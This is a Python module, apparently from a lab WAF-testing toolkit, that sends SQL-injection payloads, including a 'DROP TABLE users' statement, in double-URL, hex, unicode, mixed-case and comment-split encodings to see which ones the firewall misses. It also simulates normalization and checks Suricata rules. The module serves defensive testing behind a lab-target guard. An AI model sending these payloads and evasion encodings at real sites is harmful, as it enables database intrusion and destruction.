"""Modulo 1: WAF Resilience & Encoding Layers.

Testa uma matriz payload x encoding contra um WAF de laboratorio e devolve:
- resultado por celula (PASS/BLOCK, status HTTP, latencia)
- normalizacao simulada (o que um WAF baseado em regex enxerga)
- lacunas (encodings que passaram) e a camada de normalizacao ausente
- assinaturas de deteccao recomendadas (Suricata + regra de normalizacao)
"""
from __future__ import annotations

import asyncio
import random
import re
import time
import urllib.parse

import httpx

from .guard import assert_lab_target
from . import suricata_rules

PAYLOADS_BASE: list[str] = [
    "' OR 1=1--",
    "' UNION SELECT null,null--",
    "'; DROP TABLE users--",
    "' AND SUBSTRING(@@version,1,1)='5'--",
]

SEVERITY = {
    "' OR 1=1--": "high",
    "' UNION SELECT null,null--": "critical",
    "'; DROP TABLE users--": "critical",
    "' AND SUBSTRING(@@version,1,1)='5'--": "high",
}


def encode_url(p: str) -> str:
    return urllib.parse.quote(p, safe="")


def encode_double_url(p: str) -> str:
    return urllib.parse.quote(urllib.parse.quote(p, safe=""), safe="")


def encode_hex(p: str) -> str:
    return "".join(f"%{ord(c):02x}" for c in p)


def encode_unicode(p: str) -> str:
    return "".join(f"%u{ord(c):04x}" for c in p)


def encode_mixed_case(p: str) -> str:
    return "".join(c.upper() if random.random() > 0.5 else c.lower() for c in p)


def encode_comment_split(p: str) -> str:
    return "/**/".join(p.split())


ENCODERS: list[tuple[str, object]] = [
    ("raw", lambda p: p),
    ("url", encode_url),
    ("double_url", encode_double_url),
    ("hex", encode_hex),
    ("unicode", encode_unicode),
    ("mixed_case", encode_mixed_case),
    ("comment", encode_comment_split),
]

# Camada de normalizacao que o WAF precisa ter para enxergar aquele encoding
REQUIRED_NORMALIZATION = {
    "raw": "casefold + regex case-insensitive",
    "url": "url_decode (1x)",
    "double_url": "url_decode recursivo (ate estabilizar)",
    "hex": "url_decode (1x) / hex_decode",
    "unicode": "unicode_decode (%uXXXX)",
    "mixed_case": "casefold (regex case-insensitive)",
    "comment": "remocao de comentarios SQL (/*...*/) antes do match",
}

ENCODER_HINT = {
    "raw": "Payload sem ofuscacao: qualquer regex de SQLi pega.",
    "url": "Encoding URL simples (%27, %20); um unico url_decode resolve.",
    "double_url": "Encoding duplo: se o WAF decodifica so 1x, o 2o decode deixa %27 literal.",
    "hex": "Todo caractere virou %xx; exige decode de percent-encoding.",
    "unicode": "Sequencias %uXXXX nao sao decodificadas por url_decode comum.",
    "mixed_case": "Troca de caixa: derruba regex sem /i ou sem casefold.",
    "comment": "Comentarios inline (/**/) quebram regex que exige espaco entre tokens.",
}

_SQLI_RE = re.compile(
    r"(?:'|%27|\"\s*)\s*(?:or|and|union|select|drop|insert|update|delete)\b"
    r"|union\s+select"
    r"|drop\s+table"
    r"|@@version",
    re.IGNORECASE,
)


def _url_decode_recursive(value: str, max_rounds: int = 5) -> str:
    """Decodifica URL repetidamente ate estabilizar (defesa contra double_url)."""
    current = value
    for _ in range(max_rounds):
        nxt = urllib.parse.unquote(current)
        if nxt == current:
            break
        current = nxt
    return current


def _unicode_decode(value: str) -> str:
    return re.sub(
        r"%u([0-9a-fA-F]{4})",
        lambda m: chr(int(m.group(1), 16)),
        value,
    )


def _strip_comments(value: str) -> str:
    return re.sub(r"/\*.*?\*/", "", value, flags=re.DOTALL)


def simulate_normalization(raw_value: str) -> dict:
    """Mostra o que cada estagio de normalizacao do WAF enxerga."""
    after_unicode = _unicode_decode(raw_value)
    after_url = _url_decode_recursive(after_unicode)
    after_comments = _strip_comments(after_url)
    normalized = after_comments.casefold()

    return {
        "raw": raw_value,
        "after_unicode_decode": after_unicode,
        "after_url_decode_recursive": after_url,
        "after_comment_strip": after_comments,
        "normalized_casefold": normalized,
        "detectado_apos_normalizacao": bool(_SQLI_RE.search(normalized)),
    }


def build_url(target_url: str, param: str, encoded: str) -> str:
    """Monta a URL sem re-encodear o valor (preserva a camada em teste)."""
    base, _, existing = target_url.partition("?")
    query = f"{param}={encoded}"
    if existing:
        query = f"{existing}&{query}"
    return f"{base}?{query}"


def summarize(results: list[dict]) -> dict:
    total = len(results)
    blocked = sum(1 for r in results if r.get("blocked"))
    passed = total - blocked
    by_encoding: dict[str, dict] = {}
    for r in results:
        key = r["encoding"]
        bucket = by_encoding.setdefault(key, {"total": 0, "blocked": 0, "passed": 0})
        bucket["total"] += 1
        if r.get("blocked"):
            bucket["blocked"] += 1
        else:
            bucket["passed"] += 1

    gaps = [r for r in results if not r.get("blocked") and r.get("status") is not None]
    errors = [r for r in results if r.get("error")]

    return {
        "total": total,
        "blocked": blocked,
        "passed": passed,
        "block_rate": round(100.0 * blocked / total, 1) if total else 0.0,
        "by_encoding": by_encoding,
        "gaps": gaps,
        "errors": len(errors),
    }


async def run_matrix(
    target_url: str,
    param: str = "q",
    jitter: tuple[float, float] = (0.3, 1.5),
    timeout: float = 10.0,
    concurrency: int = 4,
    log=None,
    payloads: list[str] | None = None,
    encoder_names: list[str] | None = None,
) -> dict:
    """Executa payloads x encoders com jitter (evita padrao temporal trivial)."""
    target_url = assert_lab_target(target_url)
    payloads = payloads or PAYLOADS_BASE
    encoders = [
        (name, fn) for name, fn in ENCODERS
        if not encoder_names or name in encoder_names
    ]

    def emit(msg: str) -> None:
        if log:
            log(msg)

    emit(f"Alvo: {target_url} (param={param})")
    emit(f"Matriz: {len(payloads)} payload(s) x {len(encoders)} encoding(s)")

    sem = asyncio.Semaphore(max(1, concurrency))
    results: list[dict] = []
    payload_index = {p: i for i, p in enumerate(payloads)}
    encoder_index = {n: i for i, (n, _) in enumerate(encoders)}
    t0 = time.time()

    async with httpx.AsyncClient(follow_redirects=False, timeout=timeout, verify=False) as client:

        async def one(base_payload: str, enc_name: str, enc_fn) -> None:
            order = (payload_index[base_payload], encoder_index[enc_name])
            async with sem:
                await asyncio.sleep(random.uniform(*jitter))
                encoded = enc_fn(base_payload)
                url = build_url(target_url, param, encoded)
                entry = {
                    "payload": base_payload,
                    "order": order,
                    "severity": SEVERITY.get(base_payload, "medium"),
                    "encoding": enc_name,
                    "encoded": encoded,
                    "url": url,
                    "status": None,
                    "blocked": False,
                    "error": None,
                    "elapsed_ms": None,
                    "normalization": simulate_normalization(encoded),
                    "required_stage": REQUIRED_NORMALIZATION.get(enc_name, "?"),
                    "encoder_hint": ENCODER_HINT.get(enc_name, ""),
                }
                started = time.perf_counter()
                try:
                    resp = await client.get(url)
                    entry["status"] = resp.status_code
                    entry["blocked"] = resp.status_code in (403, 406, 429)
                except Exception as exc:  # noqa: BLE001
                    entry["error"] = f"{type(exc).__name__}: {exc}"
                entry["elapsed_ms"] = round((time.perf_counter() - started) * 1000, 1)

                triggered = suricata_rules.evaluate(
                    encoded, method="GET", uri=f"/?{param}={encoded}"
                )
                entry["rules_triggered"] = [t["sid"] for t in triggered if t["matched"]]
                entry["rules_detail"] = triggered

                results.append(entry)
                if entry["error"]:
                    emit(f"ERROR | {enc_name:<11} | {entry['error']} | {base_payload[:32]}")
                else:
                    mark = "BLOCK" if entry["blocked"] else "PASS"
                    emit(
                        f"{mark:<5} | {enc_name:<11} | {entry['status']} | "
                        f"{entry['elapsed_ms']:>6}ms | {base_payload[:36]}"
                    )

        tasks = [one(p, n, f) for p in payloads for n, f in encoders]
        await asyncio.gather(*tasks)

    elapsed = time.time() - t0
    results.sort(key=lambda r: r["order"])
    summary = summarize(results)
    summary["elapsed_s"] = round(elapsed, 2)
    summary["matrix"] = [
        {
            "payload": r["payload"],
            "encoding": r["encoding"],
            "status": r["status"],
            "blocked": r["blocked"],
            "error": r["error"],
            "severity": r["severity"],
            "required_stage": r["required_stage"],
            "rules_triggered": r["rules_triggered"],
            "normalization": r["normalization"],
        }
        for r in results
    ]
    summary["payloads"] = payloads
    summary["encodings"] = [n for n, _ in encoders]
    summary["detail"] = results

    emit(
        f"Resumo: {summary['blocked']}/{summary['total']} bloqueados "
        f"({summary['block_rate']}%) em {summary['elapsed_s']}s"
    )
    for gap in summary["gaps"]:
        emit(
            f"GAP: {gap['payload'][:36]} | encoding={gap['encoding']} | "
            f"status={gap['status']} | falta: {gap['required_stage']}"
        )
    if not summary["gaps"] and summary["total"]:
        emit("Nenhum GAP: o WAF bloqueou todas as variantes testadas.")

    return summary
